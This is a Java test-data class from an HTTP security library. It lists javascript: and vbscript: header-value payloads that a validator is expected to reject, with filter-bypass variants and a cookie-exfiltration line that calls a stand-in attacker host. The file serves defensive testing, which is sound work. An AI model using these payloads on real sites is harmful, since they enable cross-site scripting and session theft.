/*
 * Copyright © 2025-present CUI-OpenSource-Software (info@cuioss.de)
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package de.cuioss.http.security.database;

import de.cuioss.http.security.core.UrlSecurityFailureType;

import java.util.List;

/**
 * Database of header-value pattern attacks: values that start with a script scheme.
 *
 * <p>Every entry is a {@code javascript:} or {@code vbscript:} URI as a URL parser reads it
 * ({@code SecurityDefaults.HEADER_VALUE_SCRIPT_SCHEMES}) - spelled raw, in another letter case,
 * behind leading whitespace or with a tab inside the scheme name. No request header carries such
 * a URI as its value, so the scheme is decidable from the header value alone. It is the
 * <em>only</em> rejectable property of an entry: none carries a line break, a control character
 * other than a tab, or a character outside ASCII.</p>
 *
 * <h3>Required configuration</h3>
 * <p>The scheme match rejects only when
 * {@code SecurityConfiguration.failOnSuspiciousPatterns()} is enabled, as it is under the
 * {@code strict()} and {@code paranoid()} presets. Under {@code defaults()} and
 * {@code lenient()} the same values are accepted by design.</p>
 *
 * <h3>Not in this database</h3>
 * <p>A value that mentions a script scheme behind other text - a {@code Referer} whose query
 * string carries {@code ?next=javascript:...} - and a value that starts with {@code data:} or
 * {@code file:}. Neither is decidable from the header value alone, no preset rejects them, and
 * {@code LegitimateHeaderValuesDatabase} holds them as values that must stay accepted.</p>
 *
 * <h3>Security Standards</h3>
 * <ul>
 *   <li><strong>RFC 9110, Section 5.5</strong> - field values</li>
 *   <li><strong>WHATWG URL Standard</strong> - the parser removes tabs and line breaks and skips
 *       leading spaces before it reads the scheme</li>
 *   <li><strong>CWE-79</strong> - Cross-site Scripting via a reflected header value</li>
 * </ul>
 *
 * @since 3.4
 */
public class HeaderValuePatternAttackDatabase implements AttackDatabase {

    public static final AttackTestCase JAVASCRIPT_ALERT_BASIC = new AttackTestCase(
            "javascript:alert(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI as a header value. A value reflected into a link, a redirect target or a log viewer runs as script where it is rendered.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the value starts with the javascript: scheme, which no request header carries as its value."
    );

    public static final AttackTestCase JAVASCRIPT_COOKIE_EXFILTRATION = new AttackTestCase(
            "javascript:fetch('https://evil.example/c?'+document.cookie)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI that sends the cookies of the rendering page to an attacker-controlled host.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the value starts with the javascript: scheme; what follows the scheme is not inspected."
    );

    public static final AttackTestCase JAVASCRIPT_UPPER_CASE = new AttackTestCase(
            "JAVASCRIPT:alert(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI with the scheme in upper case. A scheme is case-insensitive, so a filter matching the lower-case spelling only is bypassed.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the scheme is compared case-insensitively."
    );

    public static final AttackTestCase JAVASCRIPT_MIXED_CASE = new AttackTestCase(
            "JaVaScRiPt:alert(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI with the scheme in alternating letter case.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the scheme is compared case-insensitively."
    );

    public static final AttackTestCase JAVASCRIPT_LEADING_SPACE = new AttackTestCase(
            " javascript:alert(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI behind a leading space. A URL parser skips leading spaces before it reads the scheme.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the scheme anchor is applied to the value as a URL parser reads it, with leading spaces skipped."
    );

    public static final AttackTestCase JAVASCRIPT_LEADING_TAB = new AttackTestCase(
            "\tjavascript:alert(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI behind a leading tab, which is legal optional whitespace in a header value and which a URL parser removes.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the scheme anchor is applied to the value as a URL parser reads it, with tabs removed."
    );

    public static final AttackTestCase JAVASCRIPT_TAB_INSIDE_SCHEME = new AttackTestCase(
            "java\tscript:alert(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI with a tab inside the scheme name. A URL parser removes tabs from anywhere in its input, so the value is a javascript: URI to a browser.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the scheme anchor is applied to the value as a URL parser reads it, with tabs removed."
    );

    public static final AttackTestCase JAVASCRIPT_COMMENT_OBFUSCATION = new AttackTestCase(
            "javascript:/*comment*/alert(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI with a comment between the scheme and the call, to defeat filters matching 'javascript:alert'.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the value starts with the javascript: scheme; what follows the scheme is not inspected."
    );

    public static final AttackTestCase JAVASCRIPT_VOID = new AttackTestCase(
            "javascript:void(0)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "Script URI without a visible payload, the probe an attacker sends first to see whether the scheme passes.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the value starts with the javascript: scheme, whatever follows it."
    );

    public static final AttackTestCase JAVASCRIPT_SCHEME_ONLY = new AttackTestCase(
            "javascript:",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "The bare script scheme.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the value starts with the javascript: scheme, and nothing has to follow it."
    );

    public static final AttackTestCase VBSCRIPT_MSGBOX = new AttackTestCase(
            "vbscript:msgbox(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "VBScript URI as a header value. The vbscript: scheme runs script in legacy user agents the way javascript: does.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the value starts with the vbscript: scheme."
    );

    public static final AttackTestCase VBSCRIPT_MIXED_CASE = new AttackTestCase(
            "VbScript:MsgBox(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "VBScript URI with the scheme in mixed letter case.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the scheme is compared case-insensitively."
    );

    public static final AttackTestCase VBSCRIPT_LEADING_WHITESPACE = new AttackTestCase(
            " \t vbscript:execute(1)",
            UrlSecurityFailureType.SUSPICIOUS_PATTERN_DETECTED,
            "VBScript URI behind a run of spaces and a tab.",
            "SUSPICIOUS_PATTERN_DETECTED is expected because the scheme anchor is applied to the value as a URL parser reads it."
    );

    private static final List<AttackTestCase> ALL_ATTACK_TEST_CASES = List.of(
            JAVASCRIPT_ALERT_BASIC,
            JAVASCRIPT_COOKIE_EXFILTRATION,
            JAVASCRIPT_UPPER_CASE,
            JAVASCRIPT_MIXED_CASE,
            JAVASCRIPT_LEADING_SPACE,
            JAVASCRIPT_LEADING_TAB,
            JAVASCRIPT_TAB_INSIDE_SCHEME,
            JAVASCRIPT_COMMENT_OBFUSCATION,
            JAVASCRIPT_VOID,
            JAVASCRIPT_SCHEME_ONLY,
            VBSCRIPT_MSGBOX,
            VBSCRIPT_MIXED_CASE,
            VBSCRIPT_LEADING_WHITESPACE
    );

    @Override
    public Iterable<AttackTestCase> getAttackTestCases() {
        return ALL_ATTACK_TEST_CASES;
    }

    @Override
    public String getDatabaseName() {
        return "Header Value Pattern Attack Database";
    }

    @Override
    public String getDescription() {
        return "Database of header-value pattern attacks: values that start with the javascript: or vbscript: scheme, spelled raw, in another letter case or behind whitespace";
    }

    /**
     * JUnit 5 ArgumentsProvider for parameterized testing without a {@code @MethodSource} method.
     *
     * @since 3.4
     */
    public static class ArgumentsProvider extends AttackDatabase.ArgumentsProvider<HeaderValuePatternAttackDatabase> {
        // Implementation inherited - uses reflection to create database instance
    }
}
